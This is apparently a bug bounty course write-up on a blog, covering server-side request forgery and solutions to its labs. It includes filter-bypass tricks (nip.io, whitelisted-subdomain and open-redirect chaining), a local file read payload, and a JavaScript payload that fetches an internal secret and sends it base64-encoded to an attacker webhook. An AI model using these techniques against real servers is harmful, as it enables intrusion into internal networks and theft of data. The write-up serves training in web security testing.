# SSRF (Server Side Request Forgery)

- **Source URL:** https://medium.com/@julius.grosserode.19/ssrf-server-side-request-forgery-2bee8b84d6b6?source=rss------bug_bounty-5
- **Fetched from:** https://medium.com/feed/@julius.grosserode.19
- **Fetched:** 2026-12-10
- **Channel:** @dailybountywriteup
- **Telegram message:**  (id 10139)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
[This is part of NahamSec’s BugBounty Course series. summary + solutions.](https://medium.com/@julius.grosserode.19/hands-on-web-exploitation-course-by-nahamsec-8807aad7de58)

### Introduction

SSRF is an attack where you can make requests from the point of the webserver to other computers on the internal network of the webserver.

You may best understand it by an example. Imagine web page loads an image like this:

targetwebsite.com/proxy?loadimage=otherwebpage.com/images/1.png

As a result the webserver of the targetwebsite(not your browser!) makes a request to that other webpage and returns the answer to you. SSRF happens when you can change where the targetwebsite will make requests too:

targetwebsite.com/proxy?loadimage=http://10.0.0.1/

Now the targetwebsite will make a request to a machine on its local network and (if this local ip exsists) will return the response back to you.

This is bad because attackers shouldnt be able to accsess other computers than the webserver on that network. And normally they cant because the network is only accesible from inside. But **since the webserver is inside the network you can use an SSRF attack to let the webserver make internal request on your behalf.**

Depending on the response you get from the webserver there are diffrent types of ssrf

**Blind SSRF — scan for hosts and ports that are open**

You make a ssrf request to diffrent ports on a local ip. Ports that are open need about 80ms to responde. Ports that are closed need up to 5000ms. Like this you can scan the entire internal network for hosts and open ports.

**Full Response — Entire response from the server**

Request: GET targetwebsite.com/proxy?loadimage=http://10.0.0.1/

Response:

```
{
  "message": "Route not available",
  "routes" : [
      "/users/{user_id}",
      "/users/{user_id}/make_admin",
      "/users/{user_id}/new_password/{new_password}",
  ]
}
```
**Limited or No Response — Portions of the response (e.g Statuscode)**

Depending on the port and hosts the ssrf request returns 200 Ok status code for hosts/ports that are up and 404/408 for those who are not.

**Potential Security Measures:**

Ofcourse there will often be Blockers in place. Here is a summary and potential solutions:

- **White Listing** — allowing only certain domains — Open Redirect
- **Black Listing —** blocking certain domains — Register a CNAME that redirects to the black listed domain
- **Restricted Content Type** — Only allowing .png- depends on situation
- **Limited or No Response —** Use JS XHR request to get full content

solutions

- What type of SSRF provides no confirmation back to the browser? **Blind**
- Can you acheieve SSRF in a screenshot image created by the server? **yay**
- What protcol can be used to try and retrieve files from the server? **file://**
- What IP address can be used to find meta data information from cloud machines? **169.254.169.254**

### Basic Example

The first thing you could try when finding an ssrf is going to a webook of your choice and making requests to that with your ssrf. Nahamsec recommends [interactsh](https://app.interactsh.com/#/). Copy that url and use it for the ssrf. If succesfull you will see the request and response poping up.

Now you can get started testing for various internal stuff

- [http://127.0.0.1](http://127.0.0.1) or [http://localhost](http://localhost)
- [http://10.10.10.11](http://10.10.10.11)
- file:///etc/passwd
- smtp://

### Evading Blacklists

If you want to bypass blacklists you can use [nip.io](http://nip.io). It will redirect the ssrf vurnable machine to a destination of your choosing.

For example you can try: http://127-0-0-1.nip.io wich is itself not on any blacklist but will redirect to 127.0.0.1 (wich is on the blacklist).

If the target also blocks websites like nip.io you can try to spin up your own domain to do the job.

### Evading Whitelists

A Whitelist is where only certain domains are allowed. If this is not properly implemented you can bypass it by having a allowed domain as a subdomain.

Lets say https://hackinghub.io is whitelisted so when we try 127.0.0.1 it blocks it since its not on the list. The question now becomes in wich way does the whitelisted domain has to be in out url? Here is the solution for the lab:

https://hackinghub.io.127.0.0.1.nip.io

#### Chaining Open Redirects

Now most platforms are not **that** stupid. In the next lab there is a whitelist for https://teal.ctfio.com/ and our trick from aboth dosent work this time.

Here we can search for an Open Redirect on the whitelisted domain. If you want to read more about Open Redirects and how to find them you can [read my short aritcel about them here.](https://medium.com/@julius.grosserode.19/open-redirects-7337ea352c93)

turns out there is a simple one here: https://teal.ctfio.com/?redirect=

We can use it to redirect to localhost.

#### Via Images

In this lab you can provide an url to an image for ur profile pic. Nahamsec mentions a trick where he uses the burp intruder (in caido its the automate tab) and the favicon.ico with ssrf to get a poc.

for this he brutforces the internal infra: [http://10.10.10.X/favicon.ic](http://10.10.10.76/favicon.icd)o

where X goes from 0 to 255. Like this he found to tomcat servers.

#### HTML Injection

If you have an XSS you can also combine with SSRF. ([read more about XSS from me here](https://medium.com/@julius.grosserode.19/xss-nahamsec-aebbeefbf3a9)).

In this lab our html gets rendered into a pdf. You can use html img and iframes and set their source to internal infrastructure. Since the server renders our xss into the pdf, you might get ssrf this way.

You might also try to get a local file read via ssrf + xss with payloads like this:

\<script>window.location = “file:///etc/passwd”; \</script>

### Blind SSRF

In this lab you have a blind ssrf wich makes request anywhere you say but you cant see the response. The goal is to find the secret recepie wich can only be viewed by the Server.

The solution is hosting a html js payload wich will make the visiting server get the recepie and send it base64 encoded to our webhook.

This one is a bit more complex. First confirm that this lab is making a request. For this one i will use [https://webhook.site](https://webhook.site) since it worked better for me.

Next youll need to host your own server. NahamSec didnt explain wich on he used or how you can set one up so will cover this shortly here:

1. Have python and ngrok installed
2. Start a python local http file server: python3 -m http.server 8000
3. expose the server to the public with ngrok: ngrok http 8000

Now have this payload.html ready on the python file server

\<script>

window.location = "webhook.site/yourwebhook";

\</script>

this one is just for testing. Now take your ngrok link e.g:

https://1a2b3–456–789.ngrok-free.app/payload.html

and send it to the server. It will visit your link and redirect to your webhook. If its working you will see the request poping up on your webhook interface.

Next modify the payload. nahamsec had a diffrent version. Here is mine:

\<script>

fetch("https://lavender.ctfio.com/blind/recipe")

.then(res => res.text())

.then(txt => {

let encoded = btoa(txt);

fetch("https://webhook.site/blahblahblah?data=" + encoded);

});

\</script>

Lets go thorugh it one by one:

1. The server visits your provided link and executes that script
2. it sends a request to the recipe wich returns the secret since the server is on the internal network and therefore allowed to do so.
3. it encodes the resulting text as b64
4. it makes a new request to your webhook where it appends the encoded data as a url parameter
5. You can view and decode the request in your webhook interface.

The secret ingredient is: sugar… lots of sugar!

Note: I will put the remainding two parts of this section in the [upcoming](https://medium.com/@julius.grosserode.19/hands-on-web-exploitation-course-by-nahamsec-8807aad7de58) XML/XXE section since i think its more fitting there.
